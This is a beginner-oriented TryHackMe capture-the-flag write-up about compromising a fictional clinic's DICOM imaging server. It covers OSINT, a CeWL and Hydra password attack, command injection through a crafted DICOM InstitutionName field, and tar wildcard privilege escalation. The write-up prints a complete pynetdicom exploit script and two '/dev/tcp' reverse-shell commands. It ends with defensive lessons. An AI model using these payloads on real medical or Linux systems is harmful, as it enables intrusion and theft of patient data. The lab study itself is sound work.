# **Author:** Pruthvi

**Category:** OSINT + Linux Privilege Escalation

**Difficulty:** Medium

**Status:** Authorized testing on my own TryHackMe instance (lab environment)

> ⚠️ **Disclaimer:** This writeup was completed on a machine I was explicitly
authorized to test (my own TryHackMe room instance). Following TryHackMe's
write-up guidelines, this post contains **no flags, no real passwords, and
no IP addresses** — everything sensitive is replaced with a placeholder like
`<TARGET_IP>` so you can follow along on your own instance. Never run these
techniques against systems you don't own or don't have explicit permission
to test.
> 

## 0. Who this is for

This writeup assumes you're new to CTFs. Before every technical step I
explain **what it is** and **why we're doing it**, not just the command. If a
term is new to you, there's a one-line explanation right next to it the
first time it shows up.

---

## 1. The Scenario

Sheriff Hashley asks for help: Cypher Creek Medical Centre's imaging system
is being tampered with, and someone is quietly blackmailing the town's GP
(Dr Will Wellby) while stealing patient scans.

**Our goal, in order:**

1. Figure out *who* is behind it using OSINT (Open-Source Intelligence —
gathering information from publicly available sources like social media).
2. Re-trace how the attacker broke into the clinic's systems.
3. Get a foothold (low-privilege shell) on the target machine — this earns
the **user flag**.
4. Escalate to root (the highest privilege account on Linux) — this earns
the **root flag**.

---

## 2. Recon: What's Running on the Box?

Before touching anything, scan the target to see what services are exposed.
`nmap` is a tool that probes a target IP for open ports and tries to guess
what's running on each one.

```bash
# -sC = run default scripts, -sV = detect service versions, -p- = all ports
nmap -sC -sV -p- <TARGET_IP>
```

**What I found (fill in your own output here):**

```
# Nmap 7.95 scan initiated Wed Dec 23 20:25:46 2026 as: nmap -p 22,8080,11112 -Pn -sV -oN nmapbasicscan.txt 10.48.183.20
Nmap scan report for doctor.thm (10.48.183.20)
Host is up.

PORT      STATE    SERVICE    VERSION
22/tcp    filtered ssh
8080/tcp  filtered http-proxy
11112/tcp filtered dicom

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Dec 23 20:25:50 2026 -- 1 IP address (1 host up) scanned in 3.49 seconds

```

In the real challenge, three things usually show up:

- **SSH** (port 22) — often locked to key-only login, so password-guessing
won't help here.
- **A web portal** (commonly on port 8080) — the in-game social media sites.
- **A DICOM service** (commonly port 11112) — DICOM is the protocol medical
imaging devices (X-ray machines, PACS servers) use to send scans around a
hospital network. Seeing this port is the big clue that this challenge is
about a medical imaging system, not a normal web app.

---

## 3. OSINT: Finding the Attacker

The web portal has several fake social media clones (a forum, a "GPS
tracking" site, a Facebook-style site, etc.). The idea is to cross-reference
the same username across sites, the way a real investigator would.

**Steps:**

1. Browse the public forum and look for suspicious posts — anyone who
mentions the clinic, watching people, or "doing jobs" for money is worth
noting.
2. Take that username and search for it on the other social sites using the
portal's built-in "username lookup" tool.
3. Build a profile: real name, hobbies, writing style, anything personal.

```python
import requests
from bs4 import BeautifulSoup

url = "http://<target>:8080/towncryer/members"
soup = BeautifulSoup(requests.get(url, timeout=10).text, "html.parser")

users = [a.get_text(strip=True) for a in soup.select("td.row1 a.name, td.row2 a.name")]

for user in users:
    print(user)

with open("userfound.txt", "w") as f:
    f.write("\n".join(users))

```

save to **userlist.txt,**

Then run this,

```abap
ffuf -u http://target:8080/handlehunter?handle=FUZZ -w userlist.txt -fw 842 
```

**Why this matters:** people reuse the same username and the same personal
details (favorite things, pet names, hobbies) across every site they use.
Each site you find adds one more piece of the puzzle.

---

## 4. Cracking the Reused Password

One of the forum threads (ironically about password managers) hints at the
exact method: scrape someone's public posts into a wordlist, then "mangle"
it (capitalize words, add years, add common symbols like `!` or `123`) and
brute-force their login with it.

**Tool: `CeWL`** — a tool that crawls a website and builds a custom wordlist
out of the words it finds on the page. This is powerful because people often
use topic-related words (hobbies, pets, places) as passwords.

```bash
# -d 2  = crawl depth
# -m 3  = minimum word length
# -w    = output wordlist file
cewl -d 2 -m 3 --lowercase -w words.txt http://<TARGET_IP>:8080/towncryer/
```

Next, "mangle" the wordlist — turn `pizza` into `Pizza2019`, `Pizza2020!`,
etc. You can do this with a small script, or with Hashcat rules. Keep it
simple for a beginner version:

```bash
# Example of manual mangling with a tiny bash loop (replace words.txt / years)
while read -r word; do
  cap="$(tr '[:lower:]' '[:upper:]' <<< ${word:0:1})${word:1}"
  for year in 2018 2019 2020 2021 2022 2023; do
    echo "${cap}${year}"
    echo "${cap}${year}!"
  done
done < words.txt > mangled.txt
```

**Tool: `Hydra`** — a login brute-forcer. We point it at the social site's
login form and feed it our mangled wordlist.

```bash
hydra -L users.txt -P mangled.txt <TARGET_IP> -s 8080 \
  http-post-form "/peakbook/:login=^USER^&password=^PASS^:F=Incorrect"
```

> 💡 **Beginner tip:** the `F=` part tells Hydra what text appears on the
page when login *fails*. Hydra assumes anything that does NOT show that
text is a successful login.
> 

```abap
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-25 02:28:25

[DATA] max 16 tasks per 1 server, overall 16 tasks, 701 login tries (l:1/p:701), ~44 tries per task

[DATA] attacking http-post-form://10.49.180.148:8080/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password

[8080][http-post-form] host: 10.49.180.148   login: [REDACTED]   password: [REDACTED]

[STATUS] attack finished for 10.49.180.148 (valid pair found)
1 of 1 target successfully completed, 1 valid password found

```

---

## 5. Looting the Private Social Site

Once logged in, look around for:

- The attacker's **real identity**.
- **Private messages** between the attacker and the victim (Dr Wellby) —
this is usually where the actual attack instructions are laid out.
- Any **attachments** (screenshots, photos) shared in those messages.

```
Ben Dit:  "You keep that imaging system talking to me, and your patients'
           blood work stays off the town forum. Simple."
Ben Dit:  "Go to the X-ray console. Open Configuration -> DICOM ->
           Destinations. There's an entry for the County PACS - that's the
           one that matters. Photograph the whole screen... Don't crop
           anything. Tonight."
Dr Will:  "I opened the screen you said and photographed the whole thing."
          [Photo attachment]
```

In this challenge, the private messages walk the doctor through opening the
X-ray machine's configuration screen and photographing it. That photo
usually contains:

- The PACS (Picture Archiving and Communication System — basically the
server that stores medical scans) connection details.
- The **Called AE Title** — the "name" the destination DICOM server expects
to see before it accepts a connection.
- The **Calling AE Title** — the "name" the sending device uses to identify
itself.

**AE Title**, in plain English: DICOM devices don't use IP addresses alone
to decide who gets to talk to them — they also check a text label called an
"Application Entity Title." If you don't send the exact right one, the
server refuses you immediately.

---

## 6. Talking to the DICOM Server

**Tool: `echoscu`** (part of the `dcmtk` toolkit) — sends a DICOM "C-ECHO",
which is basically a ping for medical imaging servers. It's the simplest way
to confirm your AE titles are correct and the connection works.

```bash
echoscu <TARGET_IP> 11112 -aet <CALLING_AE> -aec <CALLED_AE> -v
```

Expected success output looks like:

```
I: Requesting Association
I: Association Accepted
I: Sending Echo Request: MsgID 1
I: Received Echo Response (Status: 0x0000 - Success)
I: Releasing Association
```

Next, figure out what the server actually supports. DICOM servers can
support several operations:

- **C-ECHO** – ping
- **C-STORE** – push/upload a file to the server
- **C-FIND / C-GET / C-MOVE** – query and pull data off the server

Try each and note what happens. In this challenge, the server only truly
supports **C-STORE** (it aborts the others as soon as you try to use them,
even if it initially "accepts" them during setup). That tells us this is a
`storescp` style receiver (a dcmtk tool built specifically to *receive*
incoming images) — so our way in is to **push** a crafted file to it, not to
pull data from it.

---

## 7. Getting a Foothold: Command Injection via DICOM Metadata

Some DICOM receivers are configured to automatically run a script every time
they receive a new image (useful for things like auto-converting formats).
If that script carelessly inserts metadata fields (like the patient's name
or the institution name) directly into a shell command, an attacker can
smuggle shell commands inside those fields. This is called **command
injection**.

**Tool: `pydicom`** (Python library) — lets us build a minimal, valid DICOM
file and set its metadata fields to whatever we want, including malicious
text.

```python
from pynetdicom import AE
from pydicom.dataset import Dataset, FileMetaDataset
from pydicom.uid import (
    ExplicitVRLittleEndian,
    SecondaryCaptureImageStorage,
    generate_uid
)
from datetime import datetime, timezone
import hashlib
import json

# Lab configuration
TARGET_IP = "10.49.180.148"
TARGET_PORT = 11112

LHOST = "<your machine ip>" #set this
LPORT = 4444

CALLING_AE = "<calling>" #set this 
CALLED_AE = "<called>" # set thits

CANARY = "ORTHANC_TEST_2026_001"

def build_dataset():
    ds = Dataset()
    meta = FileMetaDataset()

    meta.TransferSyntaxUID = ExplicitVRLittleEndian
    meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
    meta.MediaStorageSOPInstanceUID = generate_uid()
    meta.ImplementationClassUID = generate_uid()

    ds.file_meta = meta

    ds.SOPClassUID = SecondaryCaptureImageStorage
    ds.SOPInstanceUID = meta.MediaStorageSOPInstanceUID
    ds.StudyInstanceUID = generate_uid()
    ds.SeriesInstanceUID = generate_uid()

    ds.PatientName = "SYNTHETIC^TEST"
    ds.PatientID = "CANARY001"
    ds.Modality = "OT"
    
    #here here, yes only this line has major role and see above set LHOST, LPORT that's it. 
    ds.InstitutionName = f"x;bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"

    ds.Rows = 64
    ds.Columns = 64
    ds.SamplesPerPixel = 1
    ds.PhotometricInterpretation = "MONOCHROME2"
    ds.BitsAllocated = 16
    ds.BitsStored = 16
    ds.HighBit = 15
    ds.PixelRepresentation = 0
    ds.PixelData = bytes(64 * 64 * 2)

    return ds

def main():
    ds = build_dataset()

    ae = AE(ae_title=CALLING_AE)
    ae.add_requested_context(
        SecondaryCaptureImageStorage,
        ExplicitVRLittleEndian
    )

    print("[+] Connecting to Orthanc")

    assoc = ae.associate(
        TARGET_IP,
        TARGET_PORT,
        ae_title=CALLED_AE
    )

    result = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "target": TARGET_IP,
        "port": TARGET_PORT,
        "calling_ae": CALLING_AE,
        "called_ae": CALLED_AE,
        "canary": CANARY,
        "association": False,
        "c_store_status": None
    }

    if not assoc.is_established:
        result["error"] = "Association failed"
        print("[-] Association failed")
    else:
        result["association"] = True
        print("[+] Association established")

        try:
            response = assoc.send_c_store(ds)

            if response is not None:
                result["c_store_status"] = (
                    f"0x{response.Status:04X}"
                )
                print("[+] C-STORE:", result["c_store_status"])
            else:
                result["error"] = "No response"

        finally:
            assoc.release()

    with open("evidence.json", "w") as f:
        json.dump(result, f, indent=4)

    print("[+] Evidence saved to evidence.json")

if __name__ == "__main__":
    main()

```

**NOTE**:

you can create any type of code here just major weight is that you also need to add
`ae.associate` , `assoc.send_c_store`  done you are ready to send this, and yeah this is imaginary name you can create your own name `ds.InstitutionName`

Start Listener first:

```bash
nc -lvnp 4444
```

Send the probe file with `storescu` (also part of `dcmtk` — it's the
counterpart to `storescp`, used to *send* a file):

**Note:**  we already automate this part so you can try manual if you want to.

```python
╰─❯ python3 aishell.py 
[+] Connecting to Orthanc
[+] Association established
[+] C-STORE: 0x0000
[+] Evidence saved to evidence.json

```

We got shell:

```bash
╰─❯ nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 10.49.180.148 39914
bash: cannot set terminal process group (664): Inappropriate ioctl for device
bash: no job control in this shell
orthanc@tryhackme-2404:/$ id; whoami
uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)
orthanc
orthanc@tryhackme-2404:/$ 

```

We got `user.txt` using **‘find’** :

```bash
orthanc@tryhackme-2404:/find / -name user.txt 2>/dev/null
find / -name user.txt 2>/dev/null
/var/lib/orthanc/user.txt
orthanc@tryhackme-2404:/ cat /var/lib/orthanc/user.txt
cat /var/lib/orthanc/user.txt
THM{REDACTED_FLAG}
orthanc@tryhackme-2404:/$
```

🎉 At this point yu should have command execution as whatever low-privilege
user runs the DICOM receiver (often something like a dedicated `orthanc`
service account), and the **user flag** should be readable.

---

## 8. Privilege Escalation: Tar Wildcard Injection

Now that we have a low-privilege shell, we look for ways to become root.

**Checklist for enumeration:**

```bash
# look for cron jobs
cat /etc/crontab
ls -la /etc/cron.d/
# look for scripts/files owned by root but in a directory we can write to
find / -writable -type d 2>/dev/null
```

In this challenge, there's a root-owned cron job that periodically backs up
a folder using `tar`, like this:

```bash
# /etc/cron.d/<backup-job>
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh

# inside backup-archive.sh:
cd /var/lib/orthanc/archive && tar czf /var/backups/archive.tgz *
```

**The bug:** the `*` is a shell wildcard. When bash expands `*` into a list
of filenames, if an attacker can create files with *weird names that look
like command-line options*, `tar` will interpret them as flags instead of
filenames. This is a well-known trick documented on **GTFOBins** (a
community-maintained catalog of Unix binaries that can be abused for
privilege escalation — great resource to bookmark).

Since the archive directory is writable by our low-privilege user, we can
drop in two specially-named files:

```bash
cd /var/lib/orthanc/archive

echo '/bin/bash -c "/bin/sh -i >& /dev/tcp/<vpn-ip>/5050 0>&1"' > exploit.sh
chmod +x exploit.sh

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
```

**What's happening here:**

- `--checkpoint=1` tells tar to pause after every 1 file it processes.
- `--checkpoint-action=exec=...` tells tar to run a command at each
checkpoint.
- Because both of those are filenames in the directory, when the cron job
runs `tar czf archive.tgz *`, the shell expands `*` to include these
filenames, and tar reads them as real options instead of filenames to
archive.
- The next time the root cron job fires (every 5 minutes in this case), tar
runs as **root** and executes our `exploit.sh`, which copies out the root
flag to a file we can read.

Start **listening** on your machine:

```bash
╰─❯ nc -lvnp 5050
Listening on 0.0.0.0 5050
Connection received on 10.49.180.148 37062
/bin/sh: 0: can't access tty; job control turned off
# ls
--checkpoint-action=exec=sh shell.sh
--checkpoint=1
1CT1
ACC-0001
CANARY001
shell.sh
# whoami
root
# cat /root/root.txt
THM{REDACTED_FLAG}
# 
```

🎉 That's full root compromise of the box.

---

## 9. Lessons Learned (Defensive Takeaways)

- **Reused passwords + public posts = free wordlist.** Anything you post
publicly can be turned into a dictionary attack against you. Use a
password manager and unique passwords per site.
- **OSINT is chainable.** One cracked account often unlocks the next clue.
Treat every username, hobby, or photo as potential attacker intelligence.
- **AE Titles are not secrets.** DICOM's "authentication" is just a text
label — if it's exposed in a screenshot, it's compromised. Real DICOM
deployments should pair AE titles with network segmentation and TLS.
- **Never feed untrusted metadata into a shell.** Any field that originates
from an external device (DICOM tags, HTTP headers, filenames, etc.) is
attacker-controlled input and must be sanitized or passed as proper
arguments, never concatenated into a shell string.
- **Never `tar czf out.tgz *` in a writable directory.** Use
`tar czf out.tgz -- *` (the `--` stops option parsing) or pass an explicit
file list instead.

---

## 10. Tools Used

| Tool | Purpose |
| --- | --- |
| `nmap` | Port/service discovery |
| Portal's OSINT clone sites | Username cross-referencing |
| `CeWL` | Build a custom wordlist from scraped text |
| `Hydra` | Brute-force login with the mangled wordlist |
| `dcmtk` (`echoscu`, `storescu`) | Talk to the DICOM/PACS server |
| `pydicom` | Craft custom DICOM files with injected metadata |
| GTFOBins (`tar`) | Reference for the privilege escalation trick |

---

## References

- TryHackMe: Advent of Cyber 2026 — https://tryhackme.com/room/adventofcyber26
- GTFOBins (tar) — https://gtfobins.github.io/gtfobins/tar/
- dcmtk documentation — https://dicom.offis.de/dcmtk.php.en
- pydicom documentation — https://pydicom.github.io/

---

*Writeup completed for educational purposes on an authorized TryHackMe
instance. No flags, credentials, or target IP addresses are included.*
